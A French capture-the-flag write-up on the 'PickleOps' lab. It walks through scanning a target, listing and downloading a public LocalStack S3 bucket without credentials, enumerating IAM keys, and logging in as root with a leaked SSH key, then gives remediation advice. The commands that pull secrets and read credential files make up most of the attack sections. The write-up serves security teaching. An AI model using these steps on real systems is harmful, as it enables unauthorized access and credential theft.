---
layout: single
header:
  overlay_image: /assets/images/banner-024.jpg
  overlay_filter: 0.6
toc: true
toc_depth: 6
toc_label: Table of Contents
title: "Lab PickleOps : bucket S3 public (LocalStack) → clé SSH root en clair → compromission totale sans exploit"
date: 2026-12-02
categories: [CTF, Cloud]
tags: [ctf, aws, localstack, s3, ssh, misconfiguration, cloud-security, iam, flask, werkzeug, python, kali, nmap, pickle, deserialization, machine-learning, sentinelpay]
---

**Auteur :** @berrahal  
**Niveau :** Intermédiaire — 150 pts  
**Thèmes :** Cloud · AWS · Insecure Deserialization · Data Poisoning · Machine Learning  
**Flag :** `flag_944f1729_ef13_4e6c_8121_8476cd9a0e53`

---

## 1. Résumé exécutif

Test d'intrusion sur le lab **PickleOps** — simulation du système de détection de fraude bancaire nouvelle génération d'une société fictive **SentinelPay**. Accès `root` complet obtenu en chaîne via mauvaises configurations cloud.

**Vecteur :** Bucket S3 AWS (LocalStack) accessible publiquement sans authentification → clé SSH privée root stockée en clair → connexion SSH directe en tant que `root`.

> 🔴 **Criticité globale : Critique** — compromission totale du serveur en 5 étapes, sans exploit de code, uniquement par abus de mauvaises configurations cloud.

### Kill Chain (vue synthétique)

```
[Attaquant]
     │
     ▼ [ SCAN ]
  nmap -sV -p- 176.16.184.21
     │  └─ Ports ouverts : 22 (SSH) | 4566 (LocalStack AWS) | 5000 (Flask)
     │
     ▼ [ ENUM CLOUD ]
  aws s3 ls --no-sign-request (port 4566)
     │  └─ Bucket public découvert : prod-backup-infrastructure
     │
     ▼ [ EXFIL ]
  aws s3 sync s3://prod-backup-infrastructure .
     │  └─ Fichier critique : ssh-keys/prod_ssh_key_20251112.pem
     │
     ▼ [ ACCÈS ]
  ssh -i prod_ssh_key_20251112.pem root@176.16.184.21
     │  └─ Shell root immédiat — aucun mot de passe requis
     │
     ▼ [ FLAG ]
  cat /root/proof.txt
     └─ flag_944f1729_ef13_4e6c_8121_8476cd9a0e53 ✅
```

---

## 2. Informations de la cible

| Champ | Valeur |
|---|---|
| Nom du lab | PickleOps |
| Niveau | Intermédiaire |
| Points | 150 pts |
| IP cible | `176.16.184.21` |
| OS | Ubuntu Linux — OpenSSH 8.9p1 |
| Thèmes | Cloud, AWS, Insecure Deserialization, Data Poisoning, Machine Learning |
| Services exposés | `22/tcp` SSH · `4566/tcp` LocalStack AWS · `5000/tcp` Flask (Werkzeug) |
| Accès requis | VPN + Navigateur |
| Emplacement du flag | `/root/proof.txt` |

---

## 3. Reconnaissance & scan de ports

### 3.1 Objectif

Identifier les services exposés sur la cible avant toute tentative d'exploitation. Le scan nmap cartographie les ports ouverts et les versions des services pour cibler les vecteurs d'attaque.

### 3.2 Commande exécutée

```bash
nmap -sV -sC -p- 176.16.184.21 --open -T4
```

**Options :**

| Option | Rôle |
|---|---|
| `-sV` | Détecte la version exacte des services |
| `-sC` | Exécute les scripts NSE par défaut (bannières, SSH fingerprint, HTTP headers) |
| `-p-` | Scanne les 65 535 ports TCP |
| `--open` | N'affiche que les ports à l'état ouvert |
| `-T4` | Mode rapide — adapté aux labs CTF |

### 3.3 Sortie complète

```
Starting Nmap 7.991 at 2026-12-02 16:13 +0000
Nmap scan report for 176.16.184.21
Host is up (0.00033s latency).
Not shown: 65532 closed tcp ports (reset)

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13
| ssh-hostkey:
|   256 a8:73:fc:ea:1b:ed:ce:16:bf:67:e5:7d:b6:2c:32:61 (ECDSA)
|_  256 89:95:cf:5a:46:87:63:5f:e2:49:c8:65:88:48:e8:fc (ED25519)
4566/tcp open  http    TwistedWeb httpd 24.3.0
|_http-server-header: TwistedWeb/24.3.0
5000/tcp open  http    Werkzeug httpd 3.1.3 (Python 3.10.12)
|_http-title: Did not follow redirect to /login

Nmap done: 1 IP address (1 host up) scanned in 9.98 seconds
```

### 3.4 Analyse des services

| Port | Service | Analyse |
|---|---|---|
| **22** | SSH / OpenSSH 8.9p1 | Pas de CVE connue. Inutilisable sans identifiants — **vecteur d'accès final** après récupération de la clé via S3 |
| **4566** | TwistedWeb / LocalStack | **Port clé du lab.** LocalStack émule AWS sans authentification réelle. Ne devrait jamais être exposé publiquement |
| **5000** | Werkzeug / Flask | App web Python. Flask + lab nommé PickleOps → piste désérialisation Pickle. Gobuster a révélé `/admin` (HTTP 200), `/register`, `/transactions`, `/security` |

> **Transition :** Le port 4566 identifié comme LocalStack oriente immédiatement vers une énumération des services AWS simulés — c'est là que se trouve la vulnérabilité principale.

---

## 4. Énumération Cloud AWS / LocalStack

### 4.1 Health check LocalStack

```bash
curl http://176.16.184.21:4566/_localstack/health | python3 -m json.tool
```

> L'endpoint `/_localstack/health` est natif à LocalStack — API de diagnostic interne exposée publiquement par erreur. Pas d'authentification requise.

**Sortie (extrait significatif) :**

```json
{
  "services": {
    "iam": "available",
    "s3":  "running",
    "sts": "available"
  },
  "edition": "community",
  "version": "4.10.0"
}
```

> S3 en état `running` = buckets contenant des fichiers. IAM `available` = utilisateurs configurés. Ces deux services deviennent les cibles prioritaires.

### 4.2 Listage des buckets S3

```bash
export AWS_DEFAULT_REGION=us-east-1
aws --endpoint-url=http://176.16.184.21:4566 s3 ls --no-sign-request
```

**Options :**

| Option | Rôle |
|---|---|
| `--endpoint-url` | Redirige les appels AWS CLI vers LocalStack |
| `--no-sign-request` | Bypasse la signature SigV4 — le bucket est public, aucune clé AWS n'est nécessaire |

**Sortie :**

```
2025-11-12 16:56:27  fraud-detection-data
2025-11-12 16:56:28  fraud-training-datasets
2025-11-12 16:56:34  prod-backup-infrastructure    ← SUSPECT
```

> `prod-backup-infrastructure` est immédiatement suspect — les backups contiennent souvent des credentials, clés SSH, dumps de BDD, fichiers de config avec mots de passe.

### 4.3 Contenu des buckets

```bash
aws --endpoint-url=http://176.16.184.21:4566 \
  s3 ls s3://prod-backup-infrastructure --no-sign-request --recursive
```

**Sortie complète :**

```
# fraud-detection-data
2025-11-12 16:56:33  5023  fraud_training.parquet
2025-11-12 16:56:32  5023  telemetry.parquet

# fraud-training-datasets → vide

# prod-backup-infrastructure
2025-11-12 16:56:41   508  backup_job_20251112.log
2025-11-12 16:56:40   480  config-backups/app_config_20251112.json
2025-11-12 16:56:38   319  database-backups/database_backup_20251112.sql
2025-11-12 16:56:37  3389  ssh-keys/prod_ssh_key_20251112.pem    ← JACKPOT
```

> `prod_ssh_key_20251112.pem` — 3 389 octets (taille cohérente avec une clé RSA 2048 bits). **Clé SSH privée stockée en clair dans un bucket public → CVSS 10.0.**

### 4.4 Téléchargement

```bash
aws --endpoint-url=http://176.16.184.21:4566 \
  s3 sync s3://prod-backup-infrastructure . --no-sign-request
```

**Sortie :**

```
download: s3://prod-backup-infrastructure/ssh-keys/prod_ssh_key_20251112.pem
          → ./ssh-keys/prod_ssh_key_20251112.pem
download: s3://prod-backup-infrastructure/config-backups/app_config_20251112.json
          → ./config-backups/app_config_20251112.json
download: s3://prod-backup-infrastructure/database-backups/database_backup_20251112.sql
          → ./database-backups/database_backup_20251112.sql
```

### 4.5 Énumération IAM (bonus)

```bash
# Lister les utilisateurs IAM
aws --endpoint-url=http://176.16.184.21:4566 iam list-users --no-sign-request

# Lister les clés d'accès
aws --endpoint-url=http://176.16.184.21:4566 iam list-access-keys \
  --user-name training-bot --no-sign-request
```

**Sortie :**

```json
{
  "Users": [{
    "UserName": "training-bot",
    "UserId":   "o9skvg7hhay1iyxyqifb",
    "Arn":      "arn:aws:iam::000000000000:user/training-bot"
  }]
}

{
  "AccessKeyMetadata": [{
    "UserName":    "training-bot",
    "AccessKeyId": "LKIAQAAAAAAACXG5KAWQ",
    "Status":      "Active"
  }]
}
```

> L'utilisateur IAM `training-bot` avec clé active — probablement le bot qui alimente les buckets ML. Cette piste était secondaire car la clé SSH s'est révélée suffisante pour l'accès root.

---

## 5. Exploitation — Accès root via SSH

### 5.1 Préparation de la clé SSH

```bash
chmod 600 ssh-keys/prod_ssh_key_20251112.pem
```

> SSH refuse d'utiliser une clé privée si ses permissions sont trop ouvertes (erreur `Permissions 0644 are too open`). `chmod 600` restreint l'accès au seul propriétaire — obligation imposée par OpenSSH.

### 5.2 Connexion SSH

```bash
ssh -i ssh-keys/prod_ssh_key_20251112.pem root@176.16.184.21
```

**Sortie :**

```
Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by applicable law.

root@ip-176-16-184-21:~#
```

> Shell root obtenu **sans aucun exploit, sans bruteforce, sans CVE**. La clé privée téléchargée depuis S3 correspond à la clé publique présente dans `/root/.ssh/authorized_keys`. `PermitRootLogin` était activé dans `sshd_config`.

### 5.3 Capture du flag

```bash
cat /root/proof.txt
```

**Sortie :**
<p align="center"><a href="/assets/images/lol.png"><img src="/assets/images/lol.png"></a></p>

```
flag_944f1729_ef13_4e6c_8121_8476cd9a0e53
```

```bash
# Flag utilisateur (non présent dans ce lab)
cat /home/local.txt
# cat: /home/local.txt: No such file or directory
# → Un seul flag root était requis pour ce lab
```

### 5.4 Post-exploitation (vérifications)

```bash
# Identité confirmée
id
# uid=0(root) gid=0(root) groups=0(root)

# Hostname
hostname
# ip-176-16-184-21

# Clé autorisée sur le serveur
cat /root/.ssh/authorized_keys
# → Contient la clé publique correspondant à prod_ssh_key_20251112.pem

# Services en cours
ps aux | grep python
# → Werkzeug sur :5000 (app SentinelPay/Flask)

docker ps
# → Container LocalStack tournant sur :4566
```

### 🏁 Flag final

```
flag_944f1729_ef13_4e6c_8121_8476cd9a0e53
```

---

## 6. Vulnérabilités identifiées & recommandations

### 6.1 Tableau de synthèse

| # | Vulnérabilité | Composant | Sévérité | CVSS | Impact |
|---|---|---|---|---|---|
| V1 | Bucket S3 public sans authentification | LocalStack / S3 | 🔴 Critique | 10.0 | Accès à tous les fichiers |
| V2 | Clé SSH root en clair dans backup cloud | S3 / `ssh-keys/` | 🔴 Critique | 10.0 | Accès root complet |
| V3 | `PermitRootLogin` activé | `sshd_config` | 🔴 Critique | 9.8 | Privesc immédiat |
| V4 | LocalStack exposé sur interface publique | Port 4566 | 🟠 Haute | 8.6 | Enum cloud sans auth |
| V5 | Clé IAM `training-bot` active exposée | IAM / LocalStack | 🟠 Haute | 8.1 | Accès aux ressources AWS |
| V6 | `/admin` sans authentification (HTTP 200) | Flask :5000 | 🟠 Haute | 7.5 | Panel admin exposé |

### 6.2 Recommandations par vulnérabilité

**V1 — Bucket S3 public (🔴 Critique)**

- Activer **Block Public Access** sur tous les buckets S3
- Mettre en place des politiques de bucket restrictives avec `aws:SourceVpc`
- Auditer avec AWS Config rule : `s3-bucket-public-read-prohibited`
- Activer **AWS CloudTrail** pour journaliser tous les accès S3

**V2 — Clé SSH root en clair dans S3 (🔴 Critique)**

- Utiliser **AWS Secrets Manager** ou **AWS KMS** pour stocker les clés SSH
- Ne jamais sauvegarder des clés privées dans S3 sans chiffrement AES-256 côté client
- Révoquer et régénérer immédiatement toutes les clés compromises
- Implémenter une rotation automatique des clés SSH (90 jours maximum)

**V3 — `PermitRootLogin` activé (🔴 Critique)**

```bash
# /etc/ssh/sshd_config
PermitRootLogin no
```

- Créer un utilisateur de service dédié avec `sudo` limité pour les opérations nécessaires
- Activer l'authentification multi-facteurs SSH (PAM + TOTP)

**V4 — LocalStack exposé publiquement (🟠 Haute)**

- Lier LocalStack à `127.0.0.1` uniquement dans la configuration Docker
- Bloquer le port 4566 au niveau du pare-feu réseau
- Déployer LocalStack dans un réseau Docker isolé (`--network internal`)

**V5 — Clé IAM active exposée (🟠 Haute)**

- Appliquer le **principe du moindre privilège** (IAM least privilege)
- Rotation régulière des clés d'accès (maximum 90 jours)
- Désactiver toute clé inutilisée depuis plus de 90 jours

**V6 — `/admin` sans authentification (🟠 Haute)**

- Protéger toutes les routes admin avec `@login_required` + vérification de rôle
- Restreindre l'accès par IP ou VPN — le panel admin ne doit pas être accessible depuis Internet
- Implémenter une vérification de rôle admin côté serveur (jamais côté client)

### 6.3 Leçons clés

**Un seul maillon suffit :** toute la chaîne repose sur une seule erreur (bucket S3 public). Corriger V1 seul aurait empêché toute la compromission.

**Defense in depth :** même avec V1 corrigé, V3 (`PermitRootLogin`) et V4 (LocalStack exposé) restent des risques indépendants.

**Les backups sont une surface d'attaque :** les fichiers de sauvegarde contiennent souvent les secrets les plus sensibles et sont moins surveillés que les environnements de production.

**Pas d'exploit = détection plus difficile :** cette attaque n'a généré aucune signature IDS typique — uniquement des appels AWS CLI légitimes et une connexion SSH normale. Les journaux CloudTrail et `auth.log` sont les seules traces.
